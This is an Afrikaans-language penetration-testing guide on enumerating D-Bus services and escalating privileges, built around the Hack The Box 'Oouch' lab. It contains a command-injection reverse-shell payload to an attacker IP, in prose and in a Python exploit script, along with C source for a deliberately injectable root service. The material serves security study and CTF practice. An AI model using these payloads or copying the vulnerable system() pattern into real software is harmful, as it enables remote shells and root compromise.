# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>D-Bus-enumerasie en opdrag-inspuiting-voorregte-eskalasie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**GUI-enumerasie**

D-Bus word as die tussenganger vir interproseskommunikasie (IPC) in Ubuntu-rekenaaromgewings gebruik. Op Ubuntu word verskeie boodskapbusse gelyktydig gebruik: die stelselbus, wat hoofsaaklik deur **bevoorregte dienste gebruik word om dienste beskikbaar te stel wat vir die hele stelsel relevant is**, en ’n sessiebus vir elke aangemelde gebruiker, wat dienste beskikbaar stel wat slegs vir daardie spesifieke gebruiker relevant is. Die fokus is hoofsaaklik op die stelselbus vanweë die verband daarvan met dienste wat met hoër voorregte (bv. as root) loop, aangesien ons doel is om voorregte te verhoog. Daar moet op gelet word dat D-Bus se argitektuur ’n ‘roeteerder’ per sessiebus gebruik, wat verantwoordelik is daarvoor om kliëntboodskappe na die toepaslike dienste te herlei op grond van die adres wat kliënte spesifiseer vir die diens waarmee hulle wil kommunikeer.<sup>[[1]](#references)</sup>

Dienste op D-Bus word gedefinieer deur die **objekte** en **koppelvlakke** wat hulle beskikbaar stel. Objekte kan vergelyk word met klasinstansies in standaard-OOP-tale, waar elke instansie uniek deur ’n **objekpad** geïdentifiseer word. Hierdie pad, soortgelyk aan ’n lêerstelselpad, identifiseer elke objek wat deur die diens beskikbaar gestel word, uniek. ’n Belangrike koppelvlak vir navorsingsdoeleindes is die **org.freedesktop.DBus.Introspectable** -koppelvlak, wat ’n enkele metode bevat: Introspect. Hierdie metode gee ’n XML-voorstelling terug van die metodes, seine en eienskappe wat die objek ondersteun. Hier fokus ons op metodes en laat ons eienskappe en seine buite rekening.

Vir kommunikasie met die D-Bus-koppelvlak is twee nutsmiddels gebruik: ’n CLI-nutsmiddel genaamd **gdbus** om metodes wat deur D-Bus beskikbaar gestel word maklik in skrifte aan te roep, en [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), ’n Python-gebaseerde GUI-nutsmiddel wat ontwerp is om die dienste wat op elke bus beskikbaar is, te lys en die objekte binne elke diens te vertoon.

```bash
sudo apt-get install d-feet
```

As jy die **sessiebus** nagaan, bevestig eers die huidige adres:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

Die eerste prent wys dienste wat by die D-Bus-stelselbus geregistreer is, met **org.debin.apt** spesifiek uitgelig nadat die System Bus-knoppie gekies is. D-Feet versoek objekte by hierdie diens en vertoon die koppelvlakke, metodes, eienskappe en seine van die gekose objekte, soos in die tweede prent gesien kan word. Elke metode se handtekening word ook uiteengesit.

’n Opvallende kenmerk is dat die diens se **proses-ID (pid)** en **opdragreël** vertoon word. Dit is nuttig om te bevestig of die diens met verhoogde voorregte loop, wat belangrik is vir die relevansie vir navorsing.

**D-Feet laat jou ook toe om metodes aan te roep**: gebruikers kan Python-uitdrukkings as parameters invoer, wat D-Feet na D-Bus-tipes omskakel voordat dit aan die diens deurgegee word.

Let egter daarop dat **verifikasie vir sommige metodes vereis word** voordat ons hulle kan aanroep. Ons ignoreer hierdie metodes, aangesien ons doel juis is om ons voorregte sonder eiebewyse te verhoog.

Let ook daarop dat sommige dienste ’n ander D-Bus-diens genaamd org.freedeskto.PolicyKit1 raadpleeg om te bepaal of ’n gebruiker sekere aksies mag uitvoer.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Enumerasie vanaf die opdragreël**

### <span class="translation-source-anchor" id="list-service-objects"></span>Lys diensobjekte

Dit is moontlik om oop D-Bus-koppelvlakke te lys met:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

Dienste gemerk as **`(activatable)`** is besonder interessant omdat hulle **nog nie loop nie**, maar ’n busversoek hulle op aanvraag kan begin. Moenie by `busctl list` stop nie; koppel dié name aan die werklike binaries wat hulle sou uitvoer.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

So kan jy vinnig sien watter `Exec=`-pad vir ’n aktiveerbare naam sal begin, en onder watter identiteit. As die binary of sy uitvoeringsketting swak beskerm is, kan ’n onaktiewe diens steeds ’n pad tot voorregte-eskalasie word.

Koppel vir ’n bevoorregte USB-beeldingsdiens sy stelselbusnaam aan die **effektiewe** beleid vir die beeldskryfhandeling. ’n Ouer verskafferreël kan ’n administratiewe Unix-groep `ResultActive=yes` gee sonder ’n wagwoordversoek; bevestig dat die huidige rekening aan daardie groep behoort, dat die sessie aktief is, dat die reël werklik gelaai is en nie oorskryf word nie, en dat die geïnstalleerde helper steeds bron- en bestemmingspaaie aanvaar wat deur die oproeper gekies is. Die diensbeskrywer of ’n ou pakketweergawe alleen bewys nie arbitrêre lêertoegang nie. Die afwesigheid van ’n aktiveringsbeskrywer sluit ook nie ’n diens uit wat reeds loop nie. Ondersoek vaste beleid- en dienslêers sonder om die beeldskryfmetode aan te roep; sien die [oorspronklike diensontleding](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/).

#### <span class="translation-source-anchor" id="connections"></span>Verbindings

[Uit Wikipedia:](https://en.wikipedia.org/wiki/D-Bus) Wanneer ’n proses ’n verbinding met ’n bus opstel, ken die bus aan die verbinding ’n spesiale busnaam toe wat ’n _unieke verbindingsnaam_ genoem word. Busname van hierdie soort is onveranderlik—dit is gewaarborg dat hulle nie verander solank die verbinding bestaan nie—and, nog belangriker, hulle kan nie gedurende die bus se leeftyd hergebruik word nie. Dit beteken dat geen ander verbinding met daardie bus ooit so ’n unieke verbindingsnaam toegewys sal kry nie, selfs al sluit dieselfde proses die verbinding met die bus en skep dit ’n nuwe een. Unieke verbindingsname is maklik herkenbaar omdat hulle met die andersins verbode dubbelpuntkarakter begin.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>Diensobjekinligting

Daarna kan jy inligting oor die koppelvlak verkry met:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Koppel ook die busnaam aan sy `systemd`-eenheid en uitvoerbare pad:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

Dit beantwoord die operasionele vraag wat tydens privesc saak maak: **as ’n metode-aanroep slaag, watter werklike binary en eenheid sal die handeling uitvoer?**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Lys koppelvlakke van ’n diensobjek

Jy moet oor voldoende toestemmings beskik.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Ondersoek die koppelvlak van ’n diensobjek

Let op dat in hierdie voorbeeld die nuutste koppelvlak wat met die parameter `tree` ontdek is, gekies is (_sien vorige afdeling_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

Let op die metode `.Block` van die koppelvlak `htb.oouch.Block` (die een waarin ons belangstel). Die "s" in die ander kolomme kan beteken dat dit ’n string verwag.

Voordat jy enigiets gevaarliks probeer, toets eers ’n **leesgerigte** of andersins laerisikometode. Só kan jy drie gevalle duidelik onderskei: verkeerde sintaksis, bereikbaar maar geweier, of bereikbaar en toegelaat.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>Koppel D-Bus-metodes aan beleide en handelinge

Introspeksie vertel jou **wat** jy kan aanroep, maar dit vertel jou nie **waarom** ’n aanroep toegelaat of geweier word nie. Vir werklike privesc-triage moet jy gewoonlik **drie lae saam** ondersoek:

1. **Aktiveringsmetadata** (`.service`-lêers of `SystemdService=`) om uit te vind watter binêre lêer en eenheid werklik sal loop.
2. **D-Bus-XML-beleid** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`) om uit te vind wie `own`, `send_destination` of `receive_sender` mag gebruik.
3. **Polkit-aksielêers** (`/usr/share/polkit-1/actions/*.policy`) om die verstekmagtigingsmodel te bepaal (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`).

Nuttige opdragte:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

**Moenie** ’n 1:1-kartering tussen ’n D-Bus-metode en ’n Polkit-aksie aanneem nie. Dieselfde metode kan ’n ander aksie kies afhangend van die objek wat gewysig word of die looptydkonteks. Daarom is die praktiese werksvloei:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` en grep die relevante `.policy`-lêers
3. laerisiko-lewendige ondersoeke met `busctl call`, `gdbus call` of `dbusmap --enable-probes --null-agent`

Volmag- of versoenbaarheidsdienste verdien ekstra aandag. ’n **volmag wat as root loop** en versoeke na ’n ander D-Bus-diens aanstuur oor sy eie voorafbepaalde verbinding, kan veroorsaak dat die agterkant elke versoek as afkomstig van UID 0 beskou, tensy die oorspronklike beller se identiteit weer bekragtig word.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>Monitering-/vasleggingskoppelvlak

Met genoeg voorregte (net `send_destination`- en `receive_sender`-voorregte is nie genoeg nie) kan jy **’n D-Bus-kommunikasie monitor**.

Om ’n **kommunikasie** te **monitor** , moet jy **root.** wees. As jy steeds probleme ondervind wanneer jy root is, kyk na [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) en [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> As jy weet hoe om ’n D-Bus-opstellinglêer te konfigureer om **nie-root-gebruikers toe te laat om die kommunikasie af te luister** , **kontak my**!

Verskillende maniere om te monitor:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

In die volgende voorbeeld word die koppelvlak `htb.oouch.Block` gemonitor en **die boodskap "**_**lalalalal**_**" word deur miscommunication gestuur**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Jy kan `capture` in plaas van `monitor` gebruik om die resultate in ’n **pcapng** -lêer te stoor wat Wireshark kan oopmaak:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>Filtreer al die geraas <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

As daar eenvoudig te veel inligting op die bus is, gee ’n pasreël soos hierdie:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

Jy kan verskeie reëls spesifiseer. As ’n boodskap by _enige_ van die reëls pas, sal die boodskap vertoon word. Soos volg:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

Sien die [D-Bus-dokumentasie](http://dbus.freedesktop.org/doc/dbus-specification.html) vir meer inligting oor die sintaksis van pasreëls.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>Meer

`busctl` het nog meer opsies; [**vind hulle almal hier**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**Kwesbare scenario**

As gebruiker **qtc binne die gasheer "oouch" van HTB** kan jy 'n **onverwagte D-Bus-konfigurasielêer** vind wat hier geleë is: _/etc/dbus-1/system.d/htb.oouch.Block.conf_:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Let uit die vorige konfigurasie op dat **jy die gebruiker `root` of `www-data` moet wees om inligting te stuur en te ontvang** via hierdie D-BUS-kommunikasie.

As gebruiker **qtc** binne die docker-houer **aeb4525789d8** kan jy 'n paar dbus-verwante kode in die lêer _/code/oouch/routes.py._ vind. Dit is die interessante kode:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Soos jy kan sien, **koppel dit aan 'n D-Bus-koppelvlak** en stuur die "client_ip" na die **"Block"-funksie** .

Aan die ander kant van die D-Bus-verbinding loop daar 'n saamgestelde C-binêre lêer. Hierdie kode **luister** op die D-Bus-verbinding **vir IP-adresse en roep iptables aan via die `system`-funksie** om die gegewe IP-adres te blokkeer.\
**Die aanroep van `system` is doelbewus kwesbaar vir opdrag-inspuiting**, dus sal 'n loonvrag soos die volgende een 'n omgekeerde dop skep: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>Misbruik dit

Aan die einde van hierdie bladsy kan jy die **volledige C-kode van die D-Bus-toepassing** vind. Daarin kan jy tussen reëls 91–97 vind **hoe die `D-Bus object path`** **en `interface name`** **geregistreer** word. Hierdie inligting is nodig om inligting na die D-Bus-verbinding te stuur:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Ook kan jy op reël 57 sien dat **die enigste geregistreerde metode** vir hierdie D-Bus-kommunikasie genoem word `Block`(_**Daarom sal die loonvragte in die volgende afdeling na die diensobjek `htb.oouch.Block`, die koppelvlak `/htb/oouch/Block` en die metodenaam `Block` gestuur word**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

Die volgende Python-kode stuur die loonvrag na die D-Bus-verbinding, na die `Block`-metode via `block_iface.Block(runme)` (_let daarop dat dit uit die vorige kodebrokkie geneem is_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl en dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` is 'n nutsprogram wat gebruik word om boodskappe na “Message Bus” te stuur
- Message Bus – sagteware wat stelsels gebruik om kommunikasie tussen toepassings maklik te maak. Dit hou verband met Message Queue (boodskappe word in volgorde gerangskik), maar in Message Bus word boodskappe volgens 'n intekeningmodel gestuur en ook baie vinnig.
- Die merker “-system” word gebruik om aan te dui dat dit 'n stelselboodskap is, nie 'n sessieboodskap nie (wat die verstek is).
- Die merker “–print-reply” word gebruik om ons boodskap behoorlik te vertoon en enige antwoorde in 'n mensleesbare formaat te ontvang.
- “–dest=Dbus-Interface-Block” Die adres van die Dbus-koppelvlak.
- “–string:” – Die tipe boodskap wat ons na die koppelvlak wil stuur. Daar is verskeie formate om boodskappe te stuur, soos double, bytes, booleans, int, objpath. Hiervan is die “objekpad” nuttig wanneer ons ’n lêerpad na die D-Bus-koppelvlak wil stuur. Ons kan in hierdie geval ’n spesiale lêer (FIFO) gebruik om ’n opdrag aan die koppelvlak oor te dra in die naam van ’n lêer. “string:;” – Dit is om die objekpad weer aan te roep waar ons die omgekeerde-dop-lêer/-opdrag van die FIFO plaas.

_Let daarop dat in `htb.oouch.Block.Block` die eerste deel (`htb.oouch.Block`) na die diensobjek verwys en die laaste deel (`.Block`) na die metodenaam verwys._

### <span class="translation-source-anchor" id="c-code"></span>C-kode

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Outomatiese enumerasiehulpmiddels (2023–2025)

Om ’n groot D-Bus-aanvalsoppervlak handmatig met `busctl`/`gdbus` te enumereer, raak vinnig ’n pyn. Twee klein FOSS-hulpmiddels wat die afgelope paar jaar vrygestel is, kan dinge tydens rooi-span- of CTF-opdragte bespoedig:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap (“Nmap vir D-Bus”)
* Outeur: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* Geskryf in C; ’n enkele statiese binêre lêer (<50 kB) wat elke objekpad deurloop, die `Introspect`-XML ophaal en dit aan die eienaar-PID/UID koppel.<sup>[[5]](#references)</sup>
* Nuttige vlae:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* Die hulpmiddel merk onbeskermde, bekende name met `!`, en wys onmiddellik watter dienste jy kan *oorneem* of watter metode-aanroepe vanaf ’n onbevoorregte dop bereikbaar is.

### uptux.py
* Outeur: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* ’n Slegs-Python-skrip wat na *skryfbare* paaie in systemd-eenhede **en** buitensporig permissiewe D-Bus-beleidlêers soek (bv. `send_destination="*"`).<sup>[[6]](#references)</sup>
* Vinnige gebruik:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* Die D-Bus-module deursoek die onderstaande gidse en lig enige diens uit wat deur ’n gewone gebruiker nageboots of gekaap kan word:
  * `/etc/dbus-1/system.d/` en `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (vervaardigeroorskrywings)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Noemenswaardige D-Bus-foute wat voorregte verhoog (2024–2025)

As jy onlangse gepubliseerde CVE’s dophou, help dit om soortgelyke onveilige patrone in pasgemaakte kode raak te sien. Twee goeie onlangse voorbeelde is:<sup>[[2]](#references)[[3]](#references)</sup>

| Jaar | CVE | Komponent | Grondoorsaak | Aanvallende les |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | Die diens wat as root uitgevoer is, het ’n D-Bus-koppelvlak blootgestel wat onbevoorregte gebruikers kon herkonfigureer, insluitend die laai van makrogedrag wat deur ’n aanvaller beheer word. | As ’n daemon **toestel-/profiel-/konfigurasiebestuur** op die stelselbus blootstel, behandel skryfbare konfigurasie en makrofunksies as primitiewe vir kode-uitvoering, nie bloot as “instellings” nie. |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | ’n Verenigbaarheidsinstaanbediener wat as root uitgevoer is, het versoeke na agtergronddienste aangestuur sonder om die oorspronklike oproeper se sekuriteitskonteks te behou, sodat agtergronddienste die instaanbediener as UID 0 vertrou het. | Behandel **D-Bus-dienste vir instaanbedieners / brûe / verenigbaarheid** as ’n afsonderlike foutklas: as hulle bevoorregte oproepe aflos, verifieer hoe die oproeper se UID/Polkit-konteks die agtergrondstelsel bereik. |

Patrone om raak te sien:
1. Diens loop **as root op die stelselbus**.
2. Daar is óf **geen magtigingskontrole** nie, óf die kontrole word teen die **verkeerde subjek** uitgevoer.
3. Die bereikbare metode verander uiteindelik die stelseltoestand: pakketinstallasie, gebruiker-/groepveranderings, selflaaiprogramkonfigurasie, toestelprofielopdaterings, lêerskrywings of direkte opdraguitvoering.

Gebruik `dbusmap --enable-probes` of ’n handmatige `busctl call` om te bevestig of ’n metode bereikbaar is, en ondersoek dan die diens se beleids-XML en Polkit-aksies om te verstaan **watter subjek** werklik gemagtig word.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Vinnige wenke vir verharding en opsporing

* Soek na beleide wat wêreldskryfbaar is of *stuur/ontvang* toelaat:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
